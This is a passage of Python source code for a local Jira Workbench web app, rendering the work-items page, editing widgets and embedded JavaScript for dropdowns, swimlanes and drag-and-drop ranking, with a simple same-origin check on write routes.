    # (every modified issue's own diff, via the same render_diff the
    # Detail page's "Local diff" already uses) rather than pushing
    # directly -- a plain confirm() dialog doesn't actually show you what
    # you're about to push, only that you're about to push *something*.
    push_all_button_html = ""
    draft_count = len(all_draft_keys(jira_dir))
    correction_count = len(pending_description_corrections(jira_dir))
    if modified_keys or draft_count or correction_count:
        review_href = f"/items/push-review?{urlencode({'return_to': return_to_url})}"
        parts = []
        if modified_keys:
            parts.append(f"{len(modified_keys)} modified")
        if draft_count:
            parts.append(f"{draft_count} draft{'s' if draft_count != 1 else ''}")
        if correction_count:
            parts.append(f"{correction_count} description correction{'s' if correction_count != 1 else ''}")
        push_all_button_html = (
            f'<a href="{review_href}" class="btn btn-primary" style="text-decoration: none;" '
            f'title="Review every locally modified issue and draft before pushing">'
            f"Review &amp; push {' + '.join(parts)}</a>"
        )
    body = f"""
        <header>
          <h1>Work items</h1>
          <p>{len(items)} of {total} synced items match the current filter.</p>
          {push_all_button_html}
          {flash_banner}
          {_filter_form(jira_dir, config, query, allowed_version_names)}
        </header>
        {bulk_edit_bar_html}
        <table class="items-table" id="items-table" data-board="{html.escape(board_value)}" data-swimlane="{html.escape(swimlane_mode)}">
          {_ItemRowRenderer.colgroup_html(leading=("24px",), trailing=("100px",) if show_scope_column else ())}
          <thead><tr>{headers}</tr></thead>
          <tbody>{"".join(rows)}</tbody>
        </table>
        {bottom_fab_html}
        {row_renderer.templates_html()}
        {pill_select_script}
        {bulk_edit_script}
        {swimlane_script}
        {board_sections_script}
        {ROW_EDIT_SCROLL_SCRIPT}
    """
    return page(
        body,
        title="Jira Workbench",
        sidebar_extra=_board_scope_section(query, boards),
        active_nav="items",
        form_wrapped=False,
    )


def _require_same_origin(request: Request) -> None:
    """No auth exists anywhere in this app -- these write routes have real
    external side effects (writing to Jira), unlike the one pre-existing
    state-changing POST (/save-filter, which only ever touches local
    config.toml), so a minimal same-origin check is worth the little it
    costs. Checked only when a browser actually sends Origin/Referer
    (normal form POSTs do) -- absent both, this lets the request through
    rather than blocking it, since this is defense-in-depth, not a real
    auth boundary, in a tool with no login system at all."""
    expected = _url_origin(str(request.url))
    for header_name in ("origin", "referer"):
        value = request.headers.get(header_name)
        if not value:
            continue
        # A present but opaque/unparseable value (e.g. ``Origin: null`` from
        # a sandboxed iframe) cannot be proven same-origin, so reject it.
        if expected is None or _url_origin(value) != expected:
            raise HTTPException(status_code=403, detail="cross-origin write request rejected")


_DEFAULT_PORTS = {"http": 80, "https": 443}


def _url_origin(value: str) -> tuple[str, str, int] | None:
    """Return the (scheme, host, effective port) origin of ``value``, or
    None when it has no parseable http(s) origin."""
    try:
        parsed = urlparse(value.strip())
        scheme = parsed.scheme.lower()
        host = (parsed.hostname or "").lower()
        port = parsed.port
    except ValueError:
        return None
    if scheme not in _DEFAULT_PORTS or not host:
        return None
    return scheme, host, port if port is not None else _DEFAULT_PORTS[scheme]


_MULTI_VALUE_ONLY_FIELD = "labels"


def _current_multi_values(fields: dict[str, Any], field: str) -> list[str]:
    raw = fields.get(field)
    if isinstance(raw, list):
        return [display_name(item).strip() for item in raw if display_name(item).strip()]
    return []


def _project_scoped_options(project_scoped_items: list[dict[str, Any]], field: str) -> list[str]:
    """Options drawn only from issues in the same project as the one being
    edited -- distinct_field_values (and label_counts, for multi-valued
    fields) is normally used unfiltered for global listings, but offering
    every value that happens to exist on ANY synced project on a single
    issue's edit control is noisy at best (hundreds of another project's
    labels) and misleading at worst (an issue type or component that isn't
    even valid for this project)."""
    return [value for value, _ in distinct_field_values(project_scoped_items, field) if value != "(none)"]


def _active_assignee_options(
    jira_dir: Path, config: WorkbenchConfig, project: str, project_scoped_items: list[dict[str, Any]]
) -> list[str]:
    """Who you can actually ASSIGN an issue to -- deliberately NOT
    _project_scoped_options(items, "assignee"), which reflects whoever
    issues in this project have ever been assigned to, including people
    who've since left: a synced issue's assignee snapshot keeps whatever
    "active": true it had the last time that one issue happened to be
    re-fetched, so it can't be trusted to reflect someone's CURRENT status.
    load_assignees is a separate, explicitly-refreshed cache of Jira's own
    Administrator/Member project-access roster (jira-wb meta refresh
    --assignees) -- the same local-cache-first/explicit-refresh pattern
    boards/versions/components already use. Falls back to the old
    (unreliable) local observation only when that cache has never been
    populated yet, so a never-refreshed project still offers something
    rather than an empty dropdown.

    config.excluded_assignees is applied on top either way -- confirmed in
    practice that Jira's own project-access roster can itself be stale
    (someone who's stopped working on a project but was never actually
    removed from its Administrator/Member role), so no purely API-derived
    source is fully trustworthy; this is the manual, user-maintained
    override for exactly that gap.

    The FILTER checklist (_filter_form, elsewhere on this page)
    intentionally keeps using unrestricted local observation instead --
    filtering by an ex-member's old issues should still work."""
    cached = load_assignees(jira_dir, project)
    if cached is not None:
        names = {
            str(user.get("displayName") or "").strip()
            for user in cached.get("assignees", [])
            if isinstance(user, dict)
        }
    else:
        names = set(_project_scoped_options(project_scoped_items, "assignee"))
    names.discard("")
    excluded = config.excluded_assignees(project)
    return sorted(name for name in names if name.strip().lower() not in excluded)


def _active_component_options(
    jira_dir: Path, project: str, component_field: str | None, project_scoped_items: list[dict[str, Any]]
) -> list[str]:
    """Every real, current value this project's component field actually
    has in Jira -- deliberately NOT _project_scoped_options(items,
    "component"), which only ever lists values that have already been
    used on at least one locally synced issue. A component/option that
    was just added in Jira (jira-wb meta refresh --components, or added
    straight from the Jira UI, e.g. a team-managed project's own Settings
    > Fields page) has no issues yet, so local observation alone can never
    show it -- it would stay invisible in the edit dropdown until someone
    had already assigned it once, a chicken-and-egg gap. Prefers the
    refreshed metadata cache (custom field options, or the native
    components cache) and falls back to local observation only when
    neither cache has ever been populated for this project."""
    if component_field and component_field != "components":
        cache = load_component_field_options(jira_dir, project, component_field)
        options = normalize_components(cache.get("options")) if cache is not None else None
    else:
        cache = load_components(jira_dir, project)
        options = normalize_components(cache.get("components")) if cache is not None else None
    if options is not None:
        names = {component_name(option).strip() for option in options}
    else:
        names = set(_project_scoped_options(project_scoped_items, "component"))
    names.discard("")
    names.discard("_unassigned")
    # A component this project has locally marked archived (see
    # metadata.set_component_archived) is no longer offered for assignment
    # here -- same treatment archived Fix Versions already get -- even
    # though it's still a real, currently-cached component name; an
    # already-assigned archived component still shows on its own item
    # (this only narrows what a *fresh* pick can choose).
    archived = archived_component_names(jira_dir, project)
    if archived:
        names = {name for name in names if name.strip().lower() not in archived}
    return sorted(names)


def _project_scoped_priority_options(project_scoped_items: list[dict[str, Any]]) -> list[str]:
    values = _project_scoped_options(project_scoped_items, "priority")
    return sorted(values, key=lambda name: PRIORITY_RANK.get(name.strip().lower(), len(PRIORITY_RANK)))


def _tag_input_editor_html(
    action: str,
    field: str,
    options: list[str],
    current: list[str],
    *,
    form_field_name: str = "value",
    extra_hidden: str = "",
) -> str:
    # A comma-separated text input with a <datalist> for autocomplete,
    # not a checkbox list -- a project's labels/versions/components can
    # run into the dozens or hundreds, and a giant checkbox stack is both
    # visually heavy and awkward to scan on a web page (unlike the TUI,
    # where a filterable full-screen picker has room to work). The
    # <datalist> only matches against the *whole* input value, so it's
    # real help for the first tag and less so once you're several tags in
    # -- a known native-HTML limitation, not a bug -- but it's still zero
    # extra JavaScript and a broad improvement over an unfiltered
    # checkbox list for anything past a handful of options.
    datalist_id = f"{field}-datalist"
    datalist_html = "".join(f'<option value="{html.escape(option)}">' for option in options if option != "(none)")
    current_text = ", ".join(current)
    return f"""
    <form method="post" action="{action}">
      <input type="hidden" name="field" value="{html.escape(field)}">
      {extra_hidden}
      <input type="text" name="{form_field_name}" value="{html.escape(current_text)}" list="{datalist_id}"
        placeholder="Comma-separated" style="width: 100%;"
        onblur="if(this.value!==this.defaultValue)this.form.submit()">
      <datalist id="{datalist_id}">{datalist_html}</datalist>
    </form>
    """


def _tag_input_bare_html(name: str, options: list[str], current: list[str]) -> str:
    """Same comma-separated text-input-plus-<datalist> as
    _tag_input_editor_html, but with no <form>/auto-submit of its own --
    for the New Issue page, whose fields all live in one shared <form>
    submitted by a single Create button rather than saved field-by-field."""
    datalist_id = f"{name}-datalist"
    datalist_html = "".join(f'<option value="{html.escape(option)}">' for option in options if option != "(none)")
    current_text = ", ".join(current)
    return f"""
    <input type="text" name="{name}" value="{html.escape(current_text)}" list="{datalist_id}"
      placeholder="Comma-separated" style="width: 100%;">
    <datalist id="{datalist_id}">{datalist_html}</datalist>
    """


def _icon_span(name: str, icon_map: dict[str, tuple[str, str]], default_icon: tuple[str, str]) -> str:
    svg, color = icon_map.get(name.strip().lower(), default_icon) if name else default_icon
    return f'<span style="color: {color}">{svg}</span>'


# Material Design's own "person" glyph -- matching this app's existing
# SVG-icon style (TYPE_ICONS_SVG/PRIORITY_ICONS_SVG) rather than an emoji,
# for the same "consistent icons, not emoji" reason those already are.
_UNASSIGNED_AVATAR_SVG = '<svg viewBox="0 0 24 24" width="14" height="14" fill="currentColor"><path d="M12 12c2.21 0 4-1.79 4-4s-1.79-4-4-4-4 1.79-4 4 1.79 4 4 4zm0 2c-2.67 0-8 1.34-8 4v2h16v-2c0-2.66-5.33-4-8-4z"/></svg>'


def _avatar_span(name: str, photo_url: str = "") -> str:
    """A small circle representing an assignee -- their real Jira avatar
    photo when a URL is known, otherwise initials on a per-user
    deterministic color (pill_color, the same hashing already used for
    label pills), or a plain grey circle with a generic person glyph for
    unassigned -- matching Jira's own avatar convention instead of this
    app's previous plain "(unassigned)"/name text with no icon at all."""
    if not name or name == "(unassigned)":
        return f'<span class="avatar-circle avatar-unassigned" title="Unassigned">{_UNASSIGNED_AVATAR_SVG}</span>'
    if photo_url:
        return f'<img class="avatar-circle" src="{html.escape(photo_url)}" alt="{html.escape(name)}" title="{html.escape(name)}">'
    initials = "".join(part[0] for part in name.split() if part)[:2].upper() or "?"
    return f'<span class="avatar-circle" style="background: {pill_color(name)}" title="{html.escape(name)}">{html.escape(initials)}</span>'


def _assignee_icon_renderer(current_name: str, current_photo_url: str) -> Callable[[str], str]:
    # icon_renderer's signature only takes the value being rendered, but a
    # real photo URL is only ever cheaply known (from the manifest/raw
    # issue) for the CURRENT assignee -- every other option row in the open
    # dropdown is just a name with no known Jira user object, so those
    # always fall back to initials.
    def render(value: str) -> str:
        return _avatar_span(value, current_photo_url if value == current_name else "")

    return render


# Shared by every page that renders at least one _icon_select_editor_html
# widget (Detail page, New Issue page -- the Items list moved to the
# unified PILL_SELECT_SCRIPT instead) -- kept as one constant rather than
# duplicated inline per page, and only actually emitted (see each page's
# own gating) when a widget that needs it is actually on screen.
ICON_SELECT_SCRIPT = """
<script>
function jiraWbIconToggle(btn) {
  var menu = btn.nextElementSibling;
  var wasOpen = menu.classList.contains('open');
  document.querySelectorAll('.icon-select-menu.open').forEach(function (m) { m.classList.remove('open'); });
  if (!wasOpen) menu.classList.add('open');
}
function jiraWbIconSelect(optionEl) {
  var form = optionEl.closest('form');
  form.querySelector('input[name="value"]').value = optionEl.getAttribute('data-value');
  form.submit();
}
function jiraWbIconSelectBare(optionEl) {
  var container = optionEl.closest('.icon-select');
  var hidden = container.querySelector('input[type="hidden"]');
  hidden.value = optionEl.getAttribute('data-value');
  container.querySelector('.icon-select-trigger').innerHTML = optionEl.innerHTML;
  container.querySelector('.icon-select-menu').classList.remove('open');
  if (container.dataset.autoSubmit === '1') hidden.closest('form').submit();
}
function jiraWbValidateRequired(form) {
  var missing = [];
  form.querySelectorAll('.icon-select input[type="hidden"][required]').forEach(function (input) {
    if (!input.value) missing.push(input.name);
  });
  if (missing.length) {
    alert('Please choose a value for: ' + missing.join(', '));
    return false;
  }
  return true;
}
document.addEventListener('click', function (e) {
  if (!e.target.closest('.icon-select')) {
    document.querySelectorAll('.icon-select-menu.open').forEach(function (m) { m.classList.remove('open'); });
  }
});
</script>
"""

# The Items list's one unified dropdown -- Type/Priority/Status/Component/
# Assignee/Fix Version all render through _pill_select_row_trigger_html now
# instead of four separate widget implementations (a native <select>, a
# custom icon-select listbox, a checkbox-list variant of that, and a text+
# datalist input). Every interactive change still auto-submits and reloads
# the whole page, exactly like every other widget in this app (see
# _text_editor_html's own docstring for why that's the deliberate baseline
# here) -- there's no client-side optimistic pill update to keep in sync,
# which is what keeps this script small despite covering both single- and
# multi-select in one set of functions.
PILL_SELECT_SCRIPT = """
<script>
function jiraWbSubmitField(form) {
  if (typeof jiraWbRememberListScroll === 'function') jiraWbRememberListScroll(form);
  form.submit();
}
function jiraWbPillCurrent(container) {
  try { return JSON.parse(container.getAttribute('data-current') || '[]'); } catch (e) { return []; }
}
function jiraWbPillPopulate(container) {
  // Lazily clones the shared <template> (see ensure_icon_template/
  // _pill_select_options_template_html) into this row's own menu, once --
  // this is the actual fix for the Items list's page-weight problem: the
  // option list (icons, avatars, every fix version) is never repeated per
  // row in the HTML the server sends, only cloned into the rows a user
  // actually opens.
  var menu = container.querySelector('.pill-select-menu');
  if (menu.dataset.populated) return menu;
  var key = container.dataset.optionsKey;
  var tpl = key && document.getElementById('tpl-' + key);
  var target = menu.querySelector('.pill-select-options');
  if (tpl) target.appendChild(tpl.content.cloneNode(true));
  menu.dataset.populated = '1';
  // Marks every currently-selected option -- one, for single-select, any
  // number for multi -- with .selected (a checkmark, see CSS) instead of a
  // native checkbox's checked state.
  var current = {};
  jiraWbPillCurrent(container).forEach(function (v) { current[v] = true; });
  target.querySelectorAll('.pill-select-option').forEach(function (el) {
    el.classList.toggle('selected', !!current[el.getAttribute('data-value')]);
  });
  return menu;
}
function jiraWbPillToggle(trigger) {
  var container = trigger.closest('.pill-select');
  if (container.dataset.saving) return;
  var menu = jiraWbPillPopulate(container);
  var wasOpen = menu.classList.contains('open');
  document.querySelectorAll('.pill-select-menu.open').forEach(function (m) {
    if (m !== menu) m.classList.remove('open');
  });
  menu.classList.toggle('open', !wasOpen);
  if (!wasOpen) {
    var filterInput = menu.querySelector('.pill-select-filter');
    if (filterInput) {
      filterInput.value = '';
      jiraWbPillApplyFilter(menu, '');
      filterInput.focus();
    }
  }
}
function jiraWbPillFilter(input) {
  jiraWbPillApplyFilter(input.closest('.pill-select-menu'), input.value.trim().toLowerCase());
}
function jiraWbPillApplyFilter(menu, needle) {
  menu.querySelectorAll('.pill-select-option').forEach(function (opt) {
    var label = opt.getAttribute('data-label') || '';
    opt.style.display = (!needle || label.indexOf(needle) !== -1) ? '' : 'none';
  });
  // Fix Version's Released/Unreleased group headers (see
  // fix_version_groups_for) hide too once every option under them is
  // filtered out, so a search doesn't leave an empty-looking header behind.
  menu.querySelectorAll('.pill-select-group-header').forEach(function (header) {
    var sibling = header.nextElementSibling;
    var anyVisible = false;
    while (sibling && !sibling.classList.contains('pill-select-group-header')) {
      if (sibling.style.display !== 'none') { anyVisible = true; break; }
      sibling = sibling.nextElementSibling;
    }
    header.style.display = anyVisible ? '' : 'none';
  });
}
function jiraWbPillOptionClick(optionEl) {
  // Single-select: sets the one value and submits immediately.
  var container = optionEl.closest('.pill-select');
  if (container.dataset.saving) return;
  var previous = jiraWbPillCurrent(container);
  var value = optionEl.getAttribute('data-value');
  var hiddenInput = container.closest('form').querySelector('input[name="' + container.dataset.valueField + '"]');
  if (hiddenInput) hiddenInput.value = value;
  container.setAttribute('data-current', JSON.stringify(value ? [value] : []));
  container.querySelector('.pill-select-menu').classList.remove('open');
  var hook = container.dataset.onSelect;
  if (hook && window[hook]) {
    window[hook](container, value, previous);
  } else {
    jiraWbSubmitField(container.closest('form'));
  }
}
function jiraWbPillSetMultiValues(container, values) {
  // Multi-select has no persistent native inputs for its current values
  // (no checkboxes anymore, see _pill_select_options_template_html) --
  // every change rebuilds one hidden input per value straight from the
  // tracked data-current list, right before submitting.
  var form = container.closest('form');
  form.querySelectorAll('input[data-pill-value="1"]').forEach(function (input) { input.remove(); });
  values.forEach(function (value) {
    var input = document.createElement('input');
    input.type = 'hidden';
    input.name = container.dataset.valueField;
    input.value = value;
    input.setAttribute('data-pill-value', '1');
    form.appendChild(input);
  });
  container.setAttribute('data-current', JSON.stringify(values));
}
function jiraWbPillMultiToggle(optionEl) {
  var container = optionEl.closest('.pill-select');
  var value = optionEl.getAttribute('data-value');
  var current = jiraWbPillCurrent(container);
  var idx = current.indexOf(value);
  var next = idx === -1 ? current.concat([value]) : current.slice(0, idx).concat(current.slice(idx + 1));
  jiraWbPillSetMultiValues(container, next);
  jiraWbSubmitField(container.closest('form'));
}
function jiraWbPillRemove(removeBtn, value) {
  // A multi-select pill's own "x" -- removeBtn is a <span>, not a real
  // nested <button> (a <button> can never legally contain another one,
  // which every row's own pills otherwise would).
  var container = removeBtn.closest('.pill-select');
  var next = jiraWbPillCurrent(container).filter(function (v) { return v !== value; });
  jiraWbPillSetMultiValues(container, next);
  jiraWbSubmitField(container.closest('form'));
}
document.addEventListener('click', function (e) {
  if (!e.target.closest('.pill-select')) {
    document.querySelectorAll('.pill-select-menu.open').forEach(function (m) { m.classList.remove('open'); });
  }
});
</script>
"""

# The Items list's status pill-select is the one field that needs a real
# on-select hook instead of PILL_SELECT_SCRIPT's default "just submit" --
# a transition into a Done-category status also needs a resolution, so
# rather than always showing a resolution picker nobody needs most of the
# time, this reveals one right at the moment of transition (mirroring
# Jira's own workflow transition screen), matching the previous native-
# <select>-based widget's own behavior exactly, just wired through
# data-on-select instead of an inline onchange.
STATUS_PILL_SCRIPT = """
<script>
function jiraWbStatusSelected(container, value) {
  var form = container.closest('form');
  var done = JSON.parse(container.dataset.done || '[]');
  var picker = form.querySelector('.resolution-picker');
  if (done.indexOf(value) !== -1) {
    picker.style.display = '';
    var resolutionTrigger = picker.querySelector('.pill-select-trigger');
    if (resolutionTrigger) resolutionTrigger.focus();
  } else {
    picker.style.display = 'none';
    var resolutionContainer = picker.querySelector('.pill-select');
    if (resolutionContainer) {
      resolutionContainer.setAttribute('data-current', '[]');
      var resolutionHidden = form.querySelector('input[name="resolution"]');
      if (resolutionHidden) resolutionHidden.value = '';
      var pills = resolutionContainer.querySelector('.pill-select-pills');
      if (pills) pills.innerHTML = '<span class="pill-select-empty">(none)</span>';
    }
    jiraWbStatusSubmit(container);
  }
}
function jiraWbStatusSubmit(container) {
  var form = container.closest('form');
  if (form.dataset.saving) return;
  form.dataset.saving = '1';
  var message = form.querySelector('[data-status-save-message]');
  if (message) message.hidden = false;
  jiraWbSubmitField(form);
}
</script>
"""

BOARD_SCOPE_SCRIPT = """
<script>
async function jiraWbScopeSelected(container, value, previous) {
  if (container.dataset.saving) return;
  var form = container.closest('form');
  var hidden = form.querySelector('input[name="target_scope"]');
  var pills = container.querySelector('.pill-select-pills');
  var original = pills.cloneNode(true);
  var error = form.querySelector('[data-scope-error]');
  if (error) error.remove();
  container.dataset.saving = '1';
  container.setAttribute('aria-busy', 'true');
  pills.textContent = 'Moving…';
  try {
    var response = await fetch(form.action, {
      method: 'POST', headers: {'Accept': 'application/json'},
      body: new URLSearchParams(new FormData(form))
    });
    var result = await response.json();
    if (!response.ok || !result.ok) throw new Error(result.error || 'Move failed');
    if (result.scope !== 'active' && result.scope !== 'backlog') throw new Error('Invalid move confirmation');
    hidden.value = result.scope;
    container.setAttribute('data-current', JSON.stringify([result.scope]));
    var pill = document.createElement('span');
    pill.className = 'pill';
    pill.textContent = result.scope === 'active' ? 'Active' : 'Backlog';
    pills.replaceChildren(pill);
    container.querySelectorAll('.pill-select-option').forEach(function (option) {
      option.classList.toggle('selected', option.dataset.value === result.scope);
    });
    // Membership and section order need the server's filtered/ranked view.
    var destination = form.querySelector('input[name="return_to"]');
    var effectiveView = new URL(destination ? destination.value : location.href, location.href);
    if (effectiveView.searchParams.get('board_scope') || document.querySelector('.section-header')) {
      jiraWbRememberListScroll(form);
      // Use the same saved-result marker as form redirects so the shared
      // list-scroll restoration code accepts this navigation.
      effectiveView.searchParams.set('flash', result.message || 'Scope updated');
      effectiveView.searchParams.set('flash_kind', 'success');
      window.location.assign(effectiveView.href);
    }
  } catch (failure) {
    hidden.value = previous[0] || '';
    container.setAttribute('data-current', JSON.stringify(previous));
    pills.replaceChildren(...original.childNodes);
    error = document.createElement('span');
    error.setAttribute('data-scope-error', '');
    error.setAttribute('role', 'alert');
    error.textContent = 'Move not confirmed: ' + failure.message + '. Refresh to check the current scope before retrying.';
    form.appendChild(error);
  } finally {
    delete container.dataset.saving;
    container.removeAttribute('aria-busy');
  }
}
</script>
"""


ROW_EDIT_SCROLL_SCRIPT = """
<script>
function jiraWbRememberListScroll(form) {
  var table = document.getElementById('items-table');
  if (!table.contains(form)) return;
  var destination = form.elements.namedItem('return_to');
  if (!destination) return;
  var content = document.querySelector('.content');
  var tableOffset = table.getBoundingClientRect().top - content.getBoundingClientRect().top;
  try {
    sessionStorage.setItem('jiraWbRowEditScroll', JSON.stringify({
      destination: destination.value,
      top: content.scrollTop,
      left: content.scrollLeft,
      tableOffset: content.scrollTop > 0 && tableOffset < content.clientHeight ? tableOffset : null
    }));
  } catch (e) {
    // Saving still works when browser storage is unavailable.
  }
}
document.addEventListener('submit', function (event) {
  jiraWbRememberListScroll(event.target);
});
(function jiraWbRestoreListScroll() {
  try {
    var raw = sessionStorage.getItem('jiraWbRowEditScroll');
    if (!raw) return;
    sessionStorage.removeItem('jiraWbRowEditScroll');
    var saved = JSON.parse(raw);
    var current = new URL(location.href);
    var destination = new URL(saved.destination, current);
    if (!current.searchParams.has('flash')) return;
    current.searchParams.delete('flash');
    current.searchParams.delete('flash_kind');
    destination.searchParams.sort();
    current.searchParams.sort();
    if (current.href !== destination.href) return;
    var content = document.querySelector('.content');
    var table = document.getElementById('items-table');
    // Keep the same position within the table even if the save banner
    // changes its vertical position. Above the table, keep the raw offset.
    var tableTop = content.scrollTop + table.getBoundingClientRect().top - content.getBoundingClientRect().top;
    content.scrollTop = saved.tableOffset === null ? saved.top : tableTop - saved.tableOffset;
    content.scrollLeft = saved.left;
  } catch (e) {
    // Storage is optional.
  }
})();
</script>
"""

# Pushing to Jira is a real live round trip (potentially several issues,
# one Jira write apiece) inside a plain <form> POST -- the only feedback
# during that wait used to be the browser tab's own loading spinner, easy
# to mistake for the click not having registered at all. jiraWbPending
# swaps the just-clicked submit button for an inline spinner + "Pushing..."
# right away (before the browser navigates away for the POST), confirming
# the click landed; the button stays disabled so a slow request can't be
# double-submitted by an impatient second click.
PUSH_PENDING_SCRIPT = """
<script>
function jiraWbPending(form, label) {
  var btn = form.querySelector('button[type="submit"]');
  if (btn) {
    btn.disabled = true;
    btn.innerHTML = '<span class="btn-spinner"></span> ' + (label || 'Pushing…');
  }
  return true;
}
</script>
"""

# Only emitted on the Items list when swimlane grouping is active (see
# render_items_page's own gating). Each swimlane-header <tr> is a plain
# clickable row, not a native <details> -- <details> can't legally wrap a
# run of sibling <tr> elements inside a <table>, so collapsing is done by
# hiding every row between one header and the next (or the table's end).
#
# Which lanes are collapsed is remembered across a reload, scoped per
# board (read from the <table>'s own data-board attribute -- the same
# board key the server already keys its per-board filter cookie on, see
# LAST_VIEW_COOKIE) via localStorage: purely a display toggle over
# already-rendered rows, never affects what's fetched/filtered
# server-side, so there's no need to round-trip it through a cookie the
# server reads. Stored alongside the swimlane mode it was recorded under
# (data-swimlane, e.g. "component" vs "status") so switching the grouping
# starts every lane expanded again instead of replaying stale collapse
# state that named a now-irrelevant set of lanes.
SWIMLANE_TOGGLE_SCRIPT = """
<script>
function jiraWbSwimlaneStorageKey() {
  var table = document.getElementById('items-table');
  return 'jiraWbSwimlaneCollapse:' + (table ? table.dataset.board : '');
}
function jiraWbSwimlaneMode() {
  var table = document.getElementById('items-table');
  return table ? table.dataset.swimlane : '';
}
function jiraWbSwimlaneStorageRead() {
  try {
    var raw = localStorage.getItem(jiraWbSwimlaneStorageKey());
    return raw ? JSON.parse(raw) : null;
  } catch (e) {
    return null;
  }
}
function jiraWbSwimlaneStorageWrite(collapsedLanes) {
  try {
    localStorage.setItem(
      jiraWbSwimlaneStorageKey(),
      JSON.stringify({ mode: jiraWbSwimlaneMode(), collapsed: collapsedLanes })
    );
  } catch (e) {
    // Private browsing / storage disabled -- collapse still works for
    // this page view, it just won't survive a reload.
  }
}
function jiraWbSwimlaneSetCollapsed(header, collapsed) {
  header.classList.toggle('collapsed', collapsed);
  var row = header.nextElementSibling;
  while (row && !row.classList.contains('swimlane-header')) {
    row.style.display = collapsed ? 'none' : '';
    row = row.nextElementSibling;
  }
}
function jiraWbToggleSwimlane(header) {
  jiraWbSwimlaneSetCollapsed(header, !header.classList.contains('collapsed'));
  var collapsedLanes = [];
  document.querySelectorAll('.swimlane-header.collapsed').forEach(function (h) {
    collapsedLanes.push(h.dataset.lane || '');
  });
  jiraWbSwimlaneStorageWrite(collapsedLanes);
}
(function jiraWbRestoreSwimlaneCollapse() {
  var stored = jiraWbSwimlaneStorageRead();
  if (!stored || stored.mode !== jiraWbSwimlaneMode()) {
    jiraWbSwimlaneStorageWrite([]);
    return;
  }
  var collapsedSet = {};
  (stored.collapsed || []).forEach(function (lane) { collapsedSet[lane] = true; });
  document.querySelectorAll('.swimlane-header').forEach(function (header) {
    if (collapsedSet[header.dataset.lane || '']) jiraWbSwimlaneSetCollapsed(header, true);
  });
})();
</script>
"""

# Only emitted on the Items list in "sections_mode" (a specific board
# selected, no explicit scope filter, no swimlane grouping -- see
# render_items_page). jiraWbToggleSection reuses the exact same collapse
# idiom as jiraWbToggleSwimlane (a section-header <tr>'s own class doubles
# as both, see the "swimlane-header section-header" row markup) -- the new
# part here is real drag-and-drop: dragging a row and dropping it (either
# on another row, to land directly before/after it, or on a section header,
# to land at that section's very start) both reorders it (Jira's Rank
# field) and, if the drop lands in the other section, moves it between
# Backlog and the board -- exactly like dragging a card in Jira's own
# backlog view. This is a real, deliberate step up in JavaScript (native
# HTML5 drag-and-drop, plus this app's first fetch()-driven write) --
# every other write in this app is a <form> POST + full-page redirect,
# but a full reload on every drag would defeat the point of dragging in
# the first place. Mouse/touch-drag only, no keyboard alternative -- an
# acknowledged accessibility gap in an otherwise keyboard-friendly app,
# accepted for this internal tool rather than blocking on it.
BOARD_SECTIONS_SCRIPT = """
<script>
var jiraWbDragKey = null;
function jiraWbToggleSection(header) {
  header.classList.toggle('collapsed');
  var collapsed = header.classList.contains('collapsed');
  var row = header.nextElementSibling;
  while (row && !row.classList.contains('section-header')) {
    row.style.display = collapsed ? 'none' : '';
    row = row.nextElementSibling;
  }
}
function jiraWbDragStart(event) {
  jiraWbDragKey = event.currentTarget.dataset.key;
  event.dataTransfer.effectAllowed = 'move';
}
function jiraWbDragOver(event) {
  event.preventDefault();
}
function jiraWbDrop(event) {
  event.preventDefault();
  var draggedKey = jiraWbDragKey;
  jiraWbDragKey = null;
  if (!draggedKey) return;
  var targetRow = event.currentTarget;
  var targetScope = targetRow.dataset.scope;
  if (!targetScope) return;
  var beforeKey = '';
  var afterKey = '';
  if (targetRow.dataset.key) {
    if (draggedKey === targetRow.dataset.key) return;
    var rect = targetRow.getBoundingClientRect();
    var dropAbove = (event.clientY - rect.top) < rect.height / 2;
    if (dropAbove) {
      beforeKey = targetRow.dataset.key;
    } else {
      var next = targetRow.nextElementSibling;
      beforeKey = (next && next.dataset.key) || '';
      // Below a section's last row there is nothing to rank before, so rank after this row.
      if (!beforeKey) afterKey = targetRow.dataset.key;
    }
  } else {
    // Dropped directly on a section header -- insert as that section's
    // first item.
    var first = targetRow.nextElementSibling;
    beforeKey = (first && first.dataset.key) || '';
  }
  var draggedRow = document.querySelector('tr[data-key="' + draggedKey + '"]');
  var project = (draggedRow && draggedRow.dataset.project) || '';
  var board = document.getElementById('sidebar-board').value;
  fetch('/items/' + draggedKey + '/board-position', {
    method: 'POST',
    headers: {'Content-Type': 'application/x-www-form-urlencoded'},
    body: new URLSearchParams({project: project, board: board, target_scope: targetScope, before_key: beforeKey, after_key: afterKey})
  }).then(function (r) { return r.json(); }).then(function (data) {
    if (!data.ok) alert('Could not move ' + draggedKey + ': ' + (data.error || 'unknown error'));
    window.location.reload();
  }).catch(function () {
    window.location.reload();
  });
}
</script>
"""


def _icon_select_editor_html(
    action: str,
    field: str,
    options: list[str],
    current: str,
    icon_map: dict[str, tuple[str, str]] | None = None,
    default_icon: tuple[str, str] | None = None,
    *,
    empty_icon_html: str | None = None,
    icon_renderer: Callable[[str], str] | None = None,
    show_trigger_label: bool = True,
    extra_hidden: str = "",
) -> str:
    # A native <option> can only ever hold plain text -- no browser will
    # render an <svg>/<span> inside one -- so getting the *exact* same
    # colored icon the Items list table uses to show up for every option
    # while the dropdown is open (not just the current selection) means
    # this can't be a real <select> at all. It's a small custom listbox
    # instead: a hidden input still carries the actual value posted to
    # /items/{key}/fields, so the server side needs no changes, but the
    # visible control is a button + absolutely-positioned option list
    # driven by the shared jiraWbIcon* functions (see render_item_detail_
    # page's <script> block, emitted once per page). This is a real,
    # deliberate step up in JavaScript from the rest of this app (which
    # otherwise sticks to inline onchange/onblur one-liners) -- the
    # trade-off explicitly chosen over either a native <select> (can't
    # show per-option icons) or emoji-in-option text (visually
    # inconsistent with the real icon set). Mouse/touch only for now --
    # unlike a native <select>, this doesn't get arrow-key option
    # navigation for free.
    #
    # icon_renderer lets a caller supply a completely different "icon"
    # source (e.g. a per-user avatar circle for Assignee) instead of the
    # fixed icon_map lookup Type/Priority use -- both still share this one
    # widget/JS rather than duplicating it. show_trigger_label=False drops
    # the text label from the *closed* trigger only (Priority: the icon
    # alone is enough once collapsed) -- every option row while the
    # dropdown is open still shows its own label, so nothing becomes
    # ambiguous when actually choosing.
    display_options = list(options)
    if current not in display_options:
        display_options = [current, *display_options]

    def icon_for(value: str) -> str:
        if icon_renderer is not None:
            return icon_renderer(value)
        # A genuinely unset value (e.g. priority, which some issue types
        # don't even have) is real Jira data, not a rendering bug -- an
        # explicit muted marker (matching _priority_icon_cell's own
